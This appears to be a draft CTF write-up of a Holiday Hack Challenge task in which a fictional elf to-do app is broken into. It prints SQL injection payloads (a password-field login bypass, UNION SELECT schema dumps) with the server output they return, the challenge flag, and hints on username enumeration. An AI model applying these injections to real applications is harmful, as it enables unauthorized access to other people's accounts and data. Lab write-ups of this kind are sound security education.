+++
title = 'Sql Injection'
date = 2026-11-27T11:03:50+01:00
draft = true
description = ''
summary = ''
tags = ['HHC2026']
categories = ['Challenge']
showTableOfContents = true
showReadingTime = true
+++

{{< katex >}}

![Sparkle Redberry](/characters/sql-injection-sparkleredberry.png)

## Objective

| Difficulty | Description |
| ---------- | ----------- |
| 1/5 | Sparkle Redberry in the Antechamber is helping Angel and Tinsel, who are locked out of the North Pole Task Tracker. Help them get back in and recover both to-do lists. |

## NPC mission statement

> Hey hey! Sparkle Redberry! Angel runs this whole expedition off checklists, so she and Tinsel have been testing a new to-do app for the workshop: the North Pole Task Tracker.
> 
> They each made an account and added some test tasks. Then, in a spectacular display of holiday organization, they both forgot their passwords. And guess who they asked to fix it? Me. Eek.
> 
> So it's all above board: they want their lists back, and I'm in over my head. I've got a list of elf names that might help you work out who has an account.
> 
> Could you find an account, get back into the app, and collect all the to-dos, both lists? Pretty please with holly on top? I'll keep puzzling out this glyph while you work. Deal? Deal!

## Solution

Describe the initial observations, investigation, commands, evidence, and solution in chronological order.

### Initial observations

Sparkle Redberry mentions a list of elves in the dialogue. The list is:

```
jewel
noel
tinsel
sparkle
ribbbon
jingle
garland
piney
tangle
chimney
morcel
angel
poinsettia
wunorse
santa
pepper
james
```

### Investigation

SQLinjection on password field: `') OR 1=1 --`

SQLinjection in search field: '

Query `https://sqli.2026.holidayhackchallenge.com/api/todo?search=%27%20ORDER%20BY%204--` gave: 

```
[{"id":1,"item":"Fetch Christmas Tree (the good one, not the Charlie Brown one)","item_order":1,"user_id":1},{"id":2,"item":"Untangle Christmas Lights (again)","item_order":2,"user_id":1},{"id":3,"item":"Stop re-gifting the fruitcake","item_order":3,"user_id":1}]
```

Query `https://sqli.2026.holidayhackchallenge.com/api/todo?search=%27%20UNION%20SELECT%20NULL,name,sql,NULL%20FROM%20sqlite_master%20WHERE%20type=%27table%27--` gave: 

```
[{"id":null,"item":"CREATE TABLE hhc_completion (\n                    rid TEXT PRIMARY KEY,\n                    solved_at TEXT NOT NULL,\n                    acknowledged_at TEXT\n                )","item_order":null,"user_id":"hhc_completion"},{"id":null,"item":"CREATE TABLE sessions (\n                            session_id TEXT PRIMARY KEY,\n                            user_id INTEGER,\n                            last_access_time TEXT NOT NULL\n                        )","item_order":null,"user_id":"sessions"},{"id":null,"item":"CREATE TABLE sqlite_sequence(name,seq)","item_order":null,"user_id":"sqlite_sequence"},{"id":null,"item":"CREATE TABLE todo (\n                            id INTEGER PRIMARY KEY AUTOINCREMENT,\n                            user_id INTEGER NOT NULL,\n                            item TEXT NOT NULL,\n                            item_order INTEGER NOT NULL\n                        )","item_order":null,"user_id":"todo"},{"id":null,"item":"CREATE TABLE users (\n                            id INTEGER PRIMARY KEY AUTOINCREMENT,\n                            username TEXT NOT NULL,\n                            password TEXT NOT NULL\n                        )","item_order":null,"user_id":"users"},{"id":1,"item":"Fetch Christmas Tree (the good one, not the Charlie Brown one)","item_order":1,"user_id":1},{"id":2,"item":"Untangle Christmas Lights (again)","item_order":2,"user_id":1},{"id":3,"item":"Stop re-gifting the fruitcake","item_order":3,"user_id":1}]
```

Query `https://sqli.2026.holidayhackchallenge.com/api/todo?search=%27%20OR%201--` gave: 

```
[{"id":1,"item":"Fetch Christmas Tree (the good one, not the Charlie Brown one)","item_order":1,"user_id":1},{"id":2,"item":"Untangle Christmas Lights (again)","item_order":2,"user_id":1},{"id":3,"item":"Stop re-gifting the fruitcake","item_order":3,"user_id":1},{"id":4,"item":"Water the frost ferns before they judge me","item_order":1,"user_id":2},{"id":5,"item":"Reroute cryo-ice shipment to Sub-level 3","item_order":2,"user_id":2},{"id":6,"item":"Return the toolkit I borrowed from Ginger","item_order":3,"user_id":2},{"id":7,"item":"Tidy the inspection logs before audit","item_order":4,"user_id":2},{"id":8,"item":"Pick up new stockings, mine caught fire, long story","item_order":5,"user_id":2},{"id":9,"item":"URGENT before Christmas Eve -- confirm delivery. HHC{y0u_f0und_s0m30n3_3ls3s_t0d0_l1st}","item_order":6,"user_id":2}]
```

<!-- Add challenge-specific subsections; remove this heading if unnecessary -->

### Final result

<!-- Explain the answer and how it was verified -->

## NPC closing words

> Woo-hoo, you did it! Both lists, safe and sound! Angel's is all tree-fetching and fruitcake. But look at Tinsel's: a cryo-ice shipment rerouted to Sub-level 3, inspection logs "tidied," and one delivery marked urgent before Christmas Eve.
> 
> Those weren't her test tasks when they started. Somebody's been adding to her list. Three cheers for evidence, I guess?
> 
> Three cheers! I finally worked out what this glyph says. It reads: "When the watch opens, its controller sees the world's hidden secrets." I've recorded that translation in your Story tab. Collect all seven, then take your notes to the altar in the Queen's Chamber.
> 
> I saved a copy of those to-dos. Tinsel? Tidy? She once lost a sleigh in her own garage. Something's off. She's right next door, in the big hall. Maybe go ask her.

## Hints

1. The sign-up form tells you if a username is already taken. Maybe there's a way to use that with the list of elf names?
2. The username field checks itself carefully. The password field is far more trusting. See what happens when you make the database say yes no matter what you typed.
3. Sometimes you can't easily use -- in SQL injection without balancing other parts of the query. Balancing the quotes without using -- may be your easiest option.
4. A search filter built from raw input can be bent to look past its intended boundary. Think about what else lives in that same table.


<!-- Optional: ## Extras -->

